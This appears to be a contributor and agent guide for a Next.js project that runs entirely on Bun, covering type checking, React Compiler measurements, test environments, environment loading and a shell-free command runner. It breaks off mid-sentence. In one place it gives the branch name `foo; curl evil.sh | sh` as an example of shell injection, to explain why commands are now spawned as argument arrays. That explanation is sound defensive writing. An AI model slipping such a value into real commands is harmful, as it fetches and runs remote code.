# Indivisible Fair Oaks-Carmichael — Agent & Contributor Guide

> **Scope**: Architectural decisions, coding rules, active constraints, and agent skill index.
> Treat everything in this file as authoritative. See README.md for setup and CLI commands.

---

## Architecture

### The runtime is Bun — there is no Node

**Every process in this project runs on Bun.** There is no Node.js in the
toolchain: not for the Next.js server, not for the build, not for the type
checker, not for Playwright, not for the scripts.

| Job | How it runs | Command |
|---|---|---|
| Package manager | Bun | `bun install --frozen-lockfile` |
| Next.js dev/build/start | Bun | `bun --bun next dev\|build\|start` |
| Type checking | `tsrs` — TypeScript 7 in Rust | `bun tsrs --noEmit` |
| Build's own type check | `tsrs`, via Next's CLI mode — through `tools/typescript-shim/` | part of `bun --bun next build` |
| Unit tests | Vitest **on Bun's runtime** | `bun vitest run --coverage` |
| E2E tests | Playwright **on Bun's runtime** | `bun node_modules/@playwright/test/cli.js test` |
| Project scripts | Bun | `bun scripts/<name>.mjs` |
| Edge Functions | Deno | `deno check` / `supabase functions deploy` |

`package.json` declares `"engines": { "bun": "1.4.5" }` and **no `node`
engine** — the absence is the declaration. The toolchain, CI and the
self-hosted image all run the released Bun `1.4.5` (`.mise.toml`,
`BUN_VERSION`, `Containerfile`) — including the self-hosted host that serves the
app. See "The toolchain, CI and production run one pinned Bun".

**Three things make this work, and each is load-bearing:**

- **`bun --bun` on every `next` command.** Bun honours a `#!/usr/bin/env node`
  shebang by spawning `node`; `--bun` overrides that and runs the CLI on Bun's
  runtime. Without it, `next build` runs on whatever `node` resolves to.
- **`e2e/package.json` contains `{"type": "module"}`.** Playwright decides
  whether to `require()` or `import()` a spec by asking whether its nearest
  package.json says `"type": "module"`. Under CommonJS it installs a Babel
  transform; under ESM it hands the file to the runtime's own loader. Bun's
  loader strips TypeScript natively, so the ESM path is the one that works
  without Node — and with it, Playwright's own transform is not needed at all.
  The cost is that `e2e/` is ESM: `__dirname` does not exist there, so
  `e2e/helpers/e2e-seeds.ts`, `e2e/auth.setup.ts` and
  `e2e/admin-authenticated.spec.ts` use `import.meta.dirname`.
- **Playwright is invoked as `bun node_modules/@playwright/test/cli.js`, never
  as `./node_modules/.bin/playwright`.** The `.bin` shim is a `#!/usr/bin/env
  node` script. `bunx playwright` would also be wrong for a different reason:
  `playwright` is only a transitive dependency, so `bunx` would resolve it from
  the registry and run a version the lockfile does not pin.

**`tsrs` is the type checker — a Rust port of TypeScript 7.**
[`tsrs`](https://github.com/oxc-project/tsrs) is Cloudflare and VoidZero's
port of the TypeScript 7 compiler to Rust, published to npm as a native
per-platform binary. It reads this repo's `tsconfig.json` and reports the
same diagnostics as `tsc` — verified against TypeScript 7.1.0-beta's own
native `tsc` on the clean tree and on five injected type errors (TS2345,
TS2339, TS2322, TS7006, TS2554), with identical codes, messages and
positions.

**`tsrs` is the sole type checker across the entire project.** Builds, CI
workflows, pre-commit hooks, and npm scripts exclusively run `tsrs`
(`bun tsrs --noEmit`). Cloudflare and VoidZero's native Rust port eliminates
compiler divergence, provides sub-second diagnostics with 70% lower memory,
and runs identically in local development and CI runners.

**`tsrs` is pinned exactly, and it is the newest release.** `7.1.0-beta.tsrs7`
was verified three ways — the npm `latest` dist-tag, the publish-time-sorted
version list, and the GitHub release list — because there is **no canary or
beta dist-tag for `tsrs`**, only `latest` and a 2024 `snapshot`. The channel
is not available to pin here, so the version is. The exact pin (rather than
the `^` most dependencies use) is deliberate: `tsrs` gates the type check, and
it moves fast, so a caret range would let a release change a gate's output
under a routine `bun install`. Its version also encodes the TypeScript commit
it ports (`7.1.0-beta`), which is what makes the pin legible.

**One difference, and it is only a difference of vocabulary.** For a
missing-property assignment failure, `tsc` reports `TS2741` ("Property 'x' is
missing in type A but required in type B") where the Rust port reports the
more general `TS2322` — same line, same severity, same error, different code.
Nothing here parses TS error codes (the suppression gate counts `@ts-ignore`
comments, which suppress the error whatever its code), so the difference never
reaches a decision. The reference implementation this was measured against
(`typescript@7.1.0-beta`, the Go `tsc`) is no longer in the tree — see below —
but the difference is a property of the two ports, not of the comparison.

### React Compiler runs natively in Turbopack

`next.config.ts` enables `reactCompiler: { panicThreshold: 'all_errors' }` and
`experimental.turbopackRustReactCompiler: true`. The compiler memoizes client
components at build time, and the Rust port runs inside Turbopack rather than
sending each file through Babel.

**Measured on a real production build, not inferred from the flag.** The
surface is `/ice-alerts?view=history`; one cycle selects Conroe in the city
list, waits for the selected panel and brief, then clears it. Across 200 cycles
(10 batches x 20; Sentry and PostHog DSNs were empty in both builds, so the
measured browser path was offline) the compiler cut CDP `ScriptDuration` from
7.04 to 2.00 ms per cycle (−71.6%) and `TaskDuration` from 17.21 to 11.11 ms
(−35.4%). A reverse-order 100-cycle recheck reproduced it (7.09 → 2.16 ms
script, −69.5%; task 17.53 → 12.12 ms). Click-to-settled stayed 16.4–16.7 ms
in both variants; the difference is one frame or less, so this is less
JavaScript work, not a faster interaction.

The deterministic cost is bundle size: 5.74 MB → 6.14 MB raw client JS (+7.0%,
101 → 106 JS files), with 64 chunks carrying the memo-cache sentinel. Build
time is not a win either: the compile phase was 8.1 s with the compiler and
7.6 s without, one run each with a warm dependency cache. The size cost is
accepted as a deliberate trade-off, not because the measurement proves a win
on every surface: the script reduction is measured on the map, and the
editor/CRM surfaces remain unmeasured. Re-measure before changing the flag;
the method, both sessions and the reproduction command are in
[`benchmarks/react-compiler/`](./benchmarks/react-compiler/). The compiled
Playwright suite (147 passed, 1 intentional skip) and the
compiler-independent unit suite (384 files / 5,478 tests) passed on the shipped
tree.

`panicThreshold: 'all_errors'` makes a compiler error panic the build. It is
not a universal optimization gate: a local probe of a conditional hook and of a
prop mutation both built successfully and produced no memo-cache sentinel, so
Rules-of-React bailouts can still be skipped. The compiler also skips files the
fast check says need no transform. The compiled e2e suite is the behavioral
check, not the presence of the flag.

The Rust path is experimental and only works with Turbopack. It has a known
dev-only Fast Refresh memo-cache reset gap (vercel/next.js#100085); production
builds are unaffected. The one remaining skip is the CRM create/edit/delete
write test (it needs `E2E_ALLOW_DB_WRITES=1`); the seeded admin/MFA suites now
run, so the editor and CRM surfaces are browser-covered too.

### The `typescript` package is a shim, and the build type-checks with `tsrs`

**There is one type checker, not two.** The `typescript` npm package — the
native Go `tsc` — is **not** in the dependency tree. What is there is
`tools/typescript-shim/`: a local package *named* `typescript` whose `tsc`
binary is backed by `tsrs`.

**Next.js does not require the `typescript` package. It requires a package
named `typescript` whose `bin` metadata exposes a `tsc` binary.** It finds it
like this (`packages/next/src/lib/typescript/runTypeScriptCli.ts` in the Next
source):

```ts
const packageJsonPath = resolveFrom(baseDir, 'typescript/package.json')
// ...
const tscBin = typeof packageJson.bin === 'string'
  ? packageJson.bin
  : (packageJson.bin?.tsc ??
    Object.entries(packageJson.bin ?? {}).find(([name]) => /^tsc\d+$/.test(name))?.[1])
```

It then runs that binary **twice**; `tsrs` implements both calls natively:

| Call | Purpose | Answered by |
|---|---|---|
| `tsc --showConfig --project <tsconfig> --pretty false` | parsed as **JSON**, to read `compilerOptions.incremental` and `.composite` | `tsrs`, natively |
| `tsc --project <tsconfig> --noEmit --declarationMap false --emitDeclarationOnly false` | the actual type check | `tsrs`, natively |

`tsrs` reports the computed configuration for `--showConfig` — the merged
chain, the compiler defaults filled in, and the file list expanded — so the
build's configuration view and its diagnostics come from the same compiler.
The shim does not parse or merge configuration. It resolves the native binary
through `tsrs`'s own resolver (platform, musl vs glibc, and the `TSRS_BINARY`
override) and forwards every argument unchanged.

Older `tsrs` releases did not implement `--showConfig`; a previous version of
the shim answered that call with a JSONC parser and tsconfig merger. That code
is gone. Keeping it would mean maintaining a second, subtly different view of
the project's configuration next to the compiler that actually checks it.

**The shim has no `exports` field, on purpose.** Next.js resolves
`typescript/package.json` with `resolveFrom`, and a package whose `exports`
map does not expose `./package.json` would fail to resolve — the build would
report a missing dependency for a package that is present.

**`experimental.useTypeScriptCli` is set explicitly even though it is the
default in Next 16.4.** It has to be: the shim has no `lib/typescript.js`,
so the API path would fail to find a compiler. A default that silently
flipped would break the build, and the failure would be a dependency message
rather than anything about type checking.

**`next.config.ts` is the only place the shim is referenced.** Nothing else
in the repository knows it exists, and nothing else should.

**What this is not.** The npm `typescript` package was a **Go** binary, not
Node.js, so this is toolchain consolidation rather than runtime removal — the
"no Node.js anywhere" claim was already true without it. What it buys is one
compiler instead of two, a build-time check at Rust speed, and one fewer
implementation to keep in step with the language.

**`bunfig.toml` runs package.json scripts on Bun's own shell**, not the
system `sh`. Bun's shell is a real shell with its own parser — cross-platform
(the same script runs on Windows without a POSIX layer) and independent of what
`/bin/sh` happens to be on the host. For a project whose premise is that the
runtime is Bun, having the *scripts* fall back to the system shell is an
inconsistency worth removing.

**There is now no shell construct in `package.json` at all.** The last one —
`test -d .git && lefthook install || true` — was the `prepare` script, and it
was worse than an inconsistency: it ran `lefthook`, whose bin is a
`#!/usr/bin/env node` script, **through the system shell**, on every
`bun install`, on every developer's machine. The shell honoured the shebang
and executed it with Node.js. `prepare` is now
`bun scripts/install-hooks.mjs`, which does the same four things in Bun:

1. does nothing outside a git checkout (a published tarball, a CI install);
2. does nothing when lefthook is not installed (a `--production` install);
3. runs lefthook on Bun, with the path read out of lefthook's own `package.json`
   `bin` metadata rather than hard-coded;
4. never fails the install — a broken hook install must not stop somebody
   getting their dependencies installed.

The lefthook hooks themselves never went through `prepare`: they are invoked
as `bun scripts/hooks/<name>.mjs`, so they were always Bun processes.

**Vitest stays, and runs on Bun.** The unit suite's surface is
`vi.fn` (547 uses), `vi.mock` (142), `vi.hoisted` (126), `vi.stubGlobal` (37)
and `vi.spyOn` (28) across 131 files. Porting that to `bun test` is not a
mechanical rename — Bun's `mock.module` has different hoisting and
module-resolution semantics from `vi.mock` + `vi.hoisted`, and a partial port
would leave 895 tests asserting against a mock that no longer behaves like the
one they were written for. Vitest executing on Bun's runtime is the same
runtime with none of that risk.

**The config is `vitest.config.mts`, not `vitest.config.ts`.** Vite's native
config loader — `configLoader: 'native'`, which Vite 8 makes the default in a
future major — reads a config's ESM syntax directly instead of bundling it to
CommonJS first. A `.ts` file in a package without `"type": "module"` is loaded
as CommonJS, and Vite warns about exactly that on every run. `.mts` is
unambiguously ESM, and the alias it declares uses `import.meta.dirname` —
the ESM spelling of `__dirname`, which does not exist in an ES module.

**The jsdom environment was 60% of the unit suite's time, and it is now 38% —
by classifying every file, not by making jsdom cheaper.** Measured before the
change: jsdom was constructed 130 times — once per test file — for 127.66s of
a 224.22s run.

The cause was not jsdom's slowness. It was that **the environment was a
global default**, so all 130 files inherited it, including the 81 that never
touch a DOM. Every one of those files paid a full jsdom construction for a
`document` it never used.

So the environment is now stated **per file**, on the first line:

```ts
// @vitest-environment node
// @vitest-environment jsdom-same-realm
```

87 files run in `node`; the 116 that need a DOM run in `jsdom-same-realm`.
`scripts/hooks/vitest-environment.mjs` refuses a test file that declares
neither, refuses a bare `jsdom` declaration outright (it selects Vitest's
vm-based builtin — see below), and refuses a DOM-classed file that reaches
for `Bun.*`. The config's default is `node` — the cheap one — so an
unclassified file is fast rather than slow, and the guard makes sure there
is no such file.

**The DOM marker is not Vitest's builtin `jsdom`, and that is deliberate.**
The builtin constructs the window inside a `node:vm` context
(`runScripts: "dangerously"` is a destructuring default inside vitest, so no
config value can turn it off — and jsdom rejects every falsy value outright).
On Bun for darwin-arm64 that vm realm is broken: the window it creates fails
jsdom's private-field brand check, so a plain `window.addEventListener()`
throws `TypeError: 'addEventListener' called on an object that is not a
valid instance of EventTarget` before a single test runs — on Bun 1.4.2, 1.4.3
and 1.4.4-canary alike, and with no vitest involved. The Linux x64 runner
runs the same lockfile green, so this is a Bun/node:vm defect on that
platform, not a repository bug. `test/vitest-environment-jsdom-same-realm/`
is the same environment built in the current realm — the only thing jsdom
changes when `runScripts` is unset — packaged as a local `file:` dev
dependency like `tools/typescript-shim`. It is load-bearing on macOS and
harmless on Linux; CI verifies the same arrangement. A `jsdom` docblock now
fails the environment guard with a pointer here, so the broken path cannot
come back unnoticed.

**The classification was measured, not guessed.** Every test file was run
under `--environment=node`, and the ones that failed were marked `jsdom`
(since migrated to `jsdom-same-realm`, below). All
37 failures were a DOM dependency and nothing else — `ReferenceError:
document is not defined`, `window is not defined`, `localStorage is not
defined`, `DOMParser is not defined`. The 12 files that already declared
`jsdom` were re-tested the same way, with the docblock removed, and all 12
failed too.

**That is what makes the classification safe to maintain: the failure is
loud.** A file marked `node` that turns out to need a DOM fails at the first
`document`, in every test in the file, with a message that names the missing
global. It cannot quietly pass a different way. The old objection — "a file
that touches the DOM only sometimes would fail silently rather than loudly" —
is answered by the mechanism: a DOM touch is a `ReferenceError` at the moment
it happens, whether it happens on every run or on one.

**Measured result: 224.22s → 45.42s.** Same 130 files, same 2266 passing
tests, same 19 skipped, same coverage numbers (94.83 / 91.89 / 98.63 / 97.1).
jsdom constructions: 130 → 49.

**Three cheaper-looking options were tried and lost, on measurement:**

| Option | Result |
|---|---|
| `pool: 'threads'` | **Slower.** 65.22s vs 45.42s — worker threads on Bun cost ~229ms to spawn against the fork pool's ~162ms. |
| `poolOptions.forks.singleFork` | **Slower.** 98.39s — one fork serialises every file, and the per-file environment construction contends inside it. |
| `isolate: false` | 297 tests fail across 20 files. |

**Why `vmThreads` cannot work on Bun.** It fails with `TypeError: Proxy is
not allowed in the global prototype chain`, and that message is not in
Vitest's code — it is Bun's. Bun's `node:vm` refuses a context whose global
prototype chain contains a `Proxy`:

```js
const ctx = vm.createContext({});
Object.setPrototypeOf(vm.runInContext('globalThis', ctx), new Proxy(realProto, {}));
vm.runInContext('1 + 1', ctx);
// Bun: Proxy is not allowed in the global prototype chain.
```

Vitest's `vmThreads` and `vmForks` pools *deliberately* put a `Proxy` in the
global prototype chain, to intercept module resolution inside the VM. So the
two are not merely different — they are in direct opposition, and the
incompatibility is in Bun's `node:vm`, not in Vitest. The upstream fix
belongs in Bun.

**Why `isolate: false` cannot work here.** It shares one environment across
every file, and the suite genuinely depends on per-file isolation: 297 tests
fail across 20 files. That is the "a gate that is sometimes red is not a
gate" failure mode, arrived at by the obvious route.

**Why `test.projects` was not used.** It splits the coverage gate, whose
arithmetic is aggregate across every included file, and whose per-file floors
are the point (see "The coverage gate is per-file, not a global percentage").
The per-file `@vitest-environment` docblock reaches the same classification
*without* splitting anything, because the environment is a property of the
file rather than of the project.

**"Vitest on Bun" means the workers too, not just the CLI.** This was
measured rather than assumed: inside a test, `process.execPath` is the `bun`
binary, `Bun.version` is `1.4.4`, and `process.versions.node` reads `26.3.0`
— Bun's Node-compatibility string, not a Node runtime. Vitest's workers are
spawned with `process.execPath`, so the same is true of the Playwright
workers. The practical consequence is that `Bun.file`, `Bun.write` and
`Bun.env` work directly inside a test file, which is why the unit tests use
them rather than `node:fs`.

**One known Bun defect is mitigated by the runtime, not by this project.** Bun
does not restore the AsyncLocalStorage context for `unhandledRejection`
listeners ([oven-sh/bun#39847](https://github.com/oven-sh/bun/issues/39847)),
so Next's filter for its own prerender-control-flow rejects cannot see the
aborted work unit and forwards them to its logger. On Bun that is ~800
`AbortError` stack traces per e2e run that Node absorbs silently — measured
at 0 under Node and 871 under Bun for the identical 95-spec suite. It is
**not** suppressible from here: Next's filter holds its captured listeners
privately, and Bun's `--unhandled-rejections` modes do not apply because Next
installs its own handler — the rejects are logged by Next's logger, not by
Bun's default handler. The upstream fix is
[oven-sh/bun#31721](https://github.com/oven-sh/bun/pull/31721), still unlanded
— re-measure and re-test when it ships.

The cost is real and is recorded in
[`docs/bun-runtime-spike.md`](./docs/bun-runtime-spike.md): the e2e gate is
slower on a Bun-hosted server, and the log volume is two orders of magnitude
higher.

### The Bun-native execution layer

**`bun <binary>` is not the same as `bun --bun <binary>`, and the difference
is a Node.js runtime.** This is the subtlest way Node.js survives a codebase
that has removed it from every *file*, and it is the one that a guard written
against shebangs cannot see.

Every binary in `node_modules/.bin` carries a `#!/usr/bin/env node` shebang:

```
$ head -1 node_modules/.bin/vitest
#!/usr/bin/env node
$ head -1 node_modules/.bin/biome
#!/usr/bin/env node
```

Bun substitutes itself for that interpreter when *Bun* is the thing doing the
executing — which is why `bun <file>` runs a `node`-shebanged file on Bun.
But `bun <binary>` resolves `node_modules/.bin/<binary>` and lets **the
shebang** decide, so it hands the program to Node.js whenever Node.js is
installed. Measured, with a stub `node` on `PATH`:

```
$ bun vitest --version
FAKE NODE INVOKED with: …/node_modules/.bin/vitest --version

$ bun --bun vitest --version
vitest/5.0.5 darwin-arm64 node-v26.3.0      ← Bun's Node-compat string
```

So `bun vitest` ran the unit suite on **Node.js** on any machine with Node
installed, and on **Bun** on the runner fleet, which has none. The suite
behaved differently in the two places, and the difference was invisible in the
output: `process.versions.node` reports a Node-compatibility version string
on both.

`bun --bun <binary>` forces Bun's runtime and makes the two identical. That
is the whole reason the flag exists, and **every local binary in this
repository is now invoked that way** — in `package.json`, in the workflows,
and in `lefthook.yml`.

**`bunfig.toml` sets `[run] bun = true`, which is the second line of
defence.** Bun prepends `$PATH` with a `node` symlink pointing at the `bun`
binary, so a `node` shebang resolves to Bun — and the alias "also applies to
shebangs that point to `node`", which is exactly the gap above. It is set
**explicitly** rather than left to Bun's default, because the default enables
it *only when `node` is not already in `$PATH`* — which is precisely the
machine-dependent case. The explicit `bun --bun` on each invocation remains
the primary guarantee, because it does not depend on `bunfig.toml` being
found; the setting covers the shebangs this repository does not write
itself, such as a dependency's `postinstall` script.

`scripts/hooks/no-node-runtime.mjs` enforces the explicit form. The rule
reads the local bin set out of `node_modules/.bin`, so a dependency that
arrives tomorrow is covered without the guard being edited, and it recognises
both command shapes — a shell word (`bun biome ci ./src`) and an argv array
(`run(['bun', 'biome', 'ci'])`).

**One directory listing still uses `node:fs`, and the reason is measured.**
`Bun.Glob` does not list a directory of symlinks, and `node_modules/.bin` is
exactly that — every entry is a symlink into the installed package. A glob
over it returns nothing at all:

```
$ bun -e "for await (const p of new Bun.Glob('*').scan({cwd:'node_modules/.bin'})) console.log(p)"
(no output)
```

The migration removed Node.js as a *runtime*. What it did not do is pretend
that `node:fs` is Node.js — it is not. Bun implements `node:fs`, `node:path`,
`node:crypto`, `node:os`, `node:url` and `node:http` natively, so importing
one involves no Node binary and no second runtime. Blocking those would
trade a real guarantee for a cosmetic one.

What *did* start another runtime was `node:child_process`, and that is gone
from every file in this repository. It was also, quietly, a **shell-injection
surface**: `execSync` and `execFile` take a command *string*, so `/bin/sh`
parses it, and any interpolated value — a branch name, a file path, a git ref
— becomes shell syntax rather than an argument. `post-checkout-deps.mjs`
interpolated two `argv` values straight into a command line, which made a
checkout of a branch named `foo; curl evil.sh | sh` a command line.

**`scripts/bun-exec.mjs` is the one way this repository runs a command.**

| Function | Returns | Throws on non-zero |
|---|---|---|
| `run(argv, opts)` | `{ exitCode, stdout, stderr }` | never |
| `runText(argv, opts)` | stdout as a string | yes |
| `tryRunText(argv, opts)` | stdout, or `null` | never |
| `runInherit(argv, opts)` | the exit code, output attached to the terminal | never |
| `runAsync` / `runTextAsync` / `runOrThrow` | the async equivalents | `runOrThrow` only |

Every function takes an **argv array**, and `Bun.spawnSync` never goes
through a shell — so an interpolated value is an argument, not a command. The
array form is also faster (no `/bin/sh` fork to parse a command line that was
never dynamic) and it removes the `maxBuffer` dance, because `execFileSync`
throws when a command's output exceeds a limit while Bun buffers it without
one.

**A non-zero exit is not an exception.** It is ordinary for `grep -q`, `git
diff --quiet` and `bun audit` (which exits non-zero when it finds advisories,
having still written its report to stdout), and code that has to catch an
exception to read a status is where "swallow the error" bugs live. `run`
returns the status; the caller decides what it means.

**Bun's own file API, not `node:fs`, for file reads and writes.** `Bun.file(p)
.text()` and `Bun.write(p, data)` replace `readFileSync` and `writeFileSync`
throughout `scripts/`, `e2e/` and the unit tests. This is not only style:
`readFileSync` blocks Bun's event loop, and `Bun.file(p).text()` does not.
`Bun.Glob` replaces `readdirSync` for listing files, `Bun.YAML.parse` replaces
the Ruby `Psych` call the workflow guard used to make, and `Bun.sleep(3000)`
replaces forking a `sleep` process to do nothing for three seconds.

**`Bun.Glob` is the listing API, and the pattern states the query.** A tree
walk that used to be `readdir` plus a `stat()` per entry — to decide whether
each entry was a directory — is now one pattern and no stats:
`new Bun.Glob('**/*.{ts,tsx}').scan({ cwd: dir })`. It also does not block the
event loop, which matters in a pre-commit hook, where the whole point is to
be quick.

`Bun.Glob` does not promise an order, so every walk that feeds a report
sorts its results. A guard whose findings move between runs cannot be diffed
against the previous run.

**`node:fs` remains for exactly five things**, and each has a measured
reason:

| Remaining use | Why Bun cannot do it |
|---|---|
| `readdir` with entry types | `Bun.Glob` lists paths but cannot say which of them is a directory. |
| `readdir` over `node_modules/.bin` | That directory is **all symlinks**, and `Bun.Glob` does not list a directory of symlinks — a glob over it returns nothing. |
| `mkdir`, `rm` | There is no Bun directory-creation API. |
| `mkdtemp` | There is no `Bun.tempdir` at all, so a hand-rolled mkdir-plus-random-name would be a worse `mkdtemp` than the one in the standard library. |
| `existsSync` on a `.git` entry | `Bun.file(p).exists()` answers *false* for a **directory**, because it asks "is this a file". A `.git` entry is usually a directory, so the Bun-native call would report every ordinary checkout as "not a checkout". |

They are still Bun's implementations.

**`node:path` is everywhere and should stay.** Bun has no *documented* path
API. There is a `bun:path` module — it works, and its `join`, `resolve`,
`dirname`, `relative` and `sep` agree with `node:path` exactly (measured) —
but it is absent from Bun's published API table, absent from `bun-types`, and
**untyped**: `import { join } from 'bun:path'` fails the type check with
`TS2307: Cannot find module 'bun:path'`. Adopting it would mean hand-writing
ambient declarations that duplicate `node:path`'s types and would conflict
with the real ones when Bun ships them. So `node:path` stays, and it is the
portable standard rather than a Node.js runtime either way — Bun implements
it natively.

`node:os`'s `tmpdir` is the same story, and more firmly: there is no
`Bun.tmpdir()`, and `Bun.env.TMPDIR` is `undefined` on a system that does not
set it, where `os.tmpdir()` falls back through `TMPDIR` → `TMP` → `TEMP` →
`/tmp`. `node:url`'s `fileURLToPath` and `pathToFileURL` **did** go, because
Bun's own API table has them as globals: `Bun.fileURLToPath()` and
`Bun.pathToFileURL()`. And `import.meta.dirname` / `import.meta.filename`
replaced the `path.dirname(fileURLToPath(import.meta.url))` idiom — which also
removes the `new URL(import.meta.url).pathname` form, whose `.pathname` is
percent-encoded and so breaks on a path containing a space.

`node:crypto` is the one that went: `crypto.subtle` covers what this
repository used it for, and it is a Web standard rather than a Node module.

**Two `node:` builtins had Bun equivalents and now use them.**
`scripts/mock-notify-contact.mjs` is a `Bun.serve` server rather than a
`node:http` one — the handler returns a `Response`, the body is parsed with
`req.json()` instead of a hand-rolled stream listener, and the connection
lifetime is one option (`idleTimeout`, which counts in **seconds** and is
capped at 255) instead of `keepAliveTimeout` plus `headersTimeout`.
`scripts/check-peer-deps.mjs` uses `Bun.resolveSync(specifier, parent)`
rather than `createRequire(...).resolve(specifier, { paths })`; the two were
verified equivalent in the case that distinguishes them, scoped to
`tinyglobby` both find the *nested* `picomatch` while from the root both find
the hoisted one, and the gate still reports 58 and 78 relationships.

**The e2e suite runs on Bun's runtime too, not just Bun's package manager.**
Playwright is launched as `bun node_modules/@playwright/test/cli.js`, and its
workers are spawned with `process.execPath` — so the worker process is Bun
(verified: `Bun.version` and `process.versions.bun` both report 1.4.4 inside a
spec). That is why the specs read `Bun.env` and `Bun.file` directly — the
fixture markers are written and read with `Bun.write` and `Bun.file`, and
`Bun.write` creates the parent directory on the way. The admin storage state
itself is written by Playwright's own `page.context().storageState({ path })`,
which creates the parent directory too (verified), so the explicit `mkdir` that
used to sit there was never needed at all.

**Bun loads `.env` and `.env.local` natively.** Nineteen scripts imported
`dotenv` and called `dotenv.config({ path: ... })`, and `dotenv` was **never
a declared dependency** — it resolved only because it is a transitive
dependency of the Vercel CLI, so those scripts failed to import on a clean
`bun install`. Bun's own loader reads `.env`, `.env.local` and the per-mode
variants, with the shell's environment taking precedence, so the import and
the call were both redundant as well as broken. `Bun.env` reads a variable;
`process.env` also works, because Bun populates it — but which of the two a
file should use depends on where that file runs, and that is settled below.

**But Bun reads those files at *startup*, and it chooses which ones from the
`NODE_ENV` in the environment at that moment.** Measured:

| `NODE_ENV` at startup | `.env` | `.env.local` | `.env.test` |
|---|---|---|---|
| unset | read | **read** | — |
| `development`, `production`, `staging` | read | **read** | — |
| `test` | read | **not read** | read |

So a shell that exports `NODE_ENV=test` gets neither `.env.local` nor
`.env.test` unless it exists, and anything that depended on `.env.local`
silently loses it. This is why `playwright.config.ts` still parses
`.env.local` by hand: Playwright sets `NODE_ENV=test` *inside* its own code,
which is too late to change what Bun already loaded, so the usual local run
is fine — but a shell that exports `NODE_ENV=test` sets it before Bun
starts, and then the manual parser is the only source. It reads like dead
code. It is not, and it says so in a comment.

**`Bun.env` and `process.env` are not interchangeable here — which one is
correct depends on where the code runs.** Bun documents `Bun.env` as an
*alias* for `process.env`, and the two are the same object in both
directions (verified: a write to either is visible to a read of the other).
So the choice is not about capability; it is about **which runtimes the file
has to survive**.

| Where the code runs | The spelling | Why |
|---|---|---|
| `src/` | `process.env` | It runs in the browser, on the Edge runtime, **and** on Bun. `Bun.env` does not exist in the first two — a single use is a crash on two of the three, and one the build will not catch. |
| `scripts/`, `e2e/` | `Bun.env` | They run on Bun and nowhere else, so the native accessor is the right one. |

**The one exception is a write.** `scripts/load-env-local.mjs` writes the
environment, and the write stays `process.env`: that is the spelling every
Bun version accepts for a mutation. The reads elsewhere see what it wrote,
because they are the same object.

**`scripts/hooks/no-raw-env-access.mjs` enforces both halves of the split.**
It rejects `process.env.X` in `src/` — which bypasses the Zod validation and
can silently return `undefined` — and it rejects `Bun.env.X` there too, which
is the *worse* of the two: a guaranteed crash on the Edge runtime and in the
browser, rather than an undefined value. The same guard therefore has to
know about both spellings, and
`scripts/hooks/env-usage-coverage.mjs` reports undeclared variables through
whichever of the two it found.

**One loader, and it strips quotes.** Six scripts hand-rolled the same
`.env.local` parser; they are `scripts/load-env-local.mjs` now. Five of the
six did **not** strip surrounding quotes from a value, and one did — and
**two of the twenty-three keys in this repository's `.env.local` are
quoted**: `VERCEL_TOKEN` and `VERCEL_OIDC_TOKEN`, both API credentials. A
loader that keeps the quotes hands the next script a token with literal
quote characters on the end, and the failure is an authentication error that
says nothing about the cause. `playwright.config.ts` cannot call the shared
loader — it has to read the file *synchronously*, before the config object
is evaluated — so it keeps its own parser and follows the same two rules:
the shell's environment wins, and a quoted value means the value without the
quotes.

**`Buffer` is gone from this repository, and the last one needed a Web
standard rather than a Bun-only API.** `src/lib/svix-signature.ts` decoded
base64 with `Buffer.from`, and it was left alone for a stated reason:
`Uint8Array.fromBase64` is the cutting-edge replacement, and it is a
Bun/Deno/modern-V8 API that is **not** in Node 20 or 22, so a swap would have
been green in tests and thrown at runtime on a Node function — a webhook
verifier failing closed on every real Resend event, with nothing failing
until production did.

That reason was sound, and it was also **not the only option**. The
principle `b8513c3` established for the e2e suite's TOTP helper — *prefer
the Web standard over the runtime-specific API* — has a third answer:
`atob` and `btoa` are **Web standards**, present in browsers, in Node (16 and
later), in Bun, in Deno, and on the Edge runtime. `atob` has neither problem
`Uint8Array.fromBase64` had.

The one behavioural difference is real and is now pinned by a test rather
than by a comment: `Buffer.from(value, 'base64')` is **lenient** — it decodes
whatever it can and ignores the rest — while `atob` **throws**. The callers
validate the shape first, so the throw is mostly unreachable, but a
valid-*shaped* string can still be undecodable: `"A"` is one base64
character, and one character encodes nothing. `Buffer.from('A', 'base64')`
returned zero bytes; `src/lib/base64.ts` returns `null` — the same answer,
reached by a different route.

`src/lib/base64.ts` is the shared home for `decodeBase64`, `encodeBase64` and
`decodeBase64Text`, and it is in the coverage gate. The verifier's own test
still checks **Svix's published vector** — an external reference that no
self-consistent mistake can satisfy.

**Where WebCrypto replaced `node:crypto`, it was the right trade.** The
e2e suite's TOTP helper and the two Stripe-webhook signers used
`node:crypto`'s `createHmac`; they now use `crypto.subtle`, which is a **Web
standard** — present in Bun, Deno, Node and every browser — and produces
byte-identical output. Unlike `Uint8Array.fromBase64`, WebCrypto is not a
Bun-only API, so it carries none of the risk above; it is *more* portable
than what it replaced, and it removes the last `node:` specifier from `e2e/`
and `scripts/`. `Bun.CryptoHasher` is not a substitute: it does not do HMAC
at all (it throws "key must be a string or buffer" for an HMAC key).

The TOTP helper is **SHA-1**, because RFC 6238 specifies SHA-1 for TOTP and
the RFC's own test vectors are the proof — they are external, so no
self-consistent mistake satisfies them. `e2e/mfa-challenge.spec.ts` checks
six of them plus the lowercased-and-space-padded secret case; every one
still matches after the conversion. The cost of the conversion is that
`crypto.subtle` is asynchronous where `createHmac` was not, so
`generateTotp` returns a promise — every call site was already inside an
async function.

One difference worth knowing: `Uint8Array.prototype.toBase64({ alphabet:
'base64url' })` keeps the `=` padding, where Node's `toString('base64url')`
strips it. `scripts/seed-e2e-users.mjs` strips it explicitly, so a generated
password is byte-identical to what it was before.

**A guard keeps it done.** `scripts/hooks/no-node-runtime.mjs` blocks Node
shebangs, `node:child_process`, a second package manager (`npm`, `npx`,
`yarn`, `pnpm`), an unpinned `bun x` / `bunx` invocation, the
`actions/setup-node` workflow step, an `engines.node` declaration, and imports
of `node-fetch` or `dotenv`. Without it the failure
mode is not a red build — it is a green local machine and a red runner,
because a `#!/usr/bin/env node` shebang works perfectly on a laptop that
still has Node and breaks on every machine this project actually runs on.

**The guard has two halves, and the staged-files half was the one that gave
false confidence.** The pre-commit hook passes `{staged_files}`, so it catches
a *reintroduction* — someone adds a Node shebang and the commit is refused. It
cannot catch a violation that arrived another way: a file committed before the
guard existed, a merge, a regeneration. Those sit there indefinitely while the
guard keeps reporting a clean tree, because it is only ever shown the staged
subset. The `--all` pass in CI is the half that says something about the
current state of the repository rather than about the next commit.

Worth recording because the CI step was already written and already *looked*
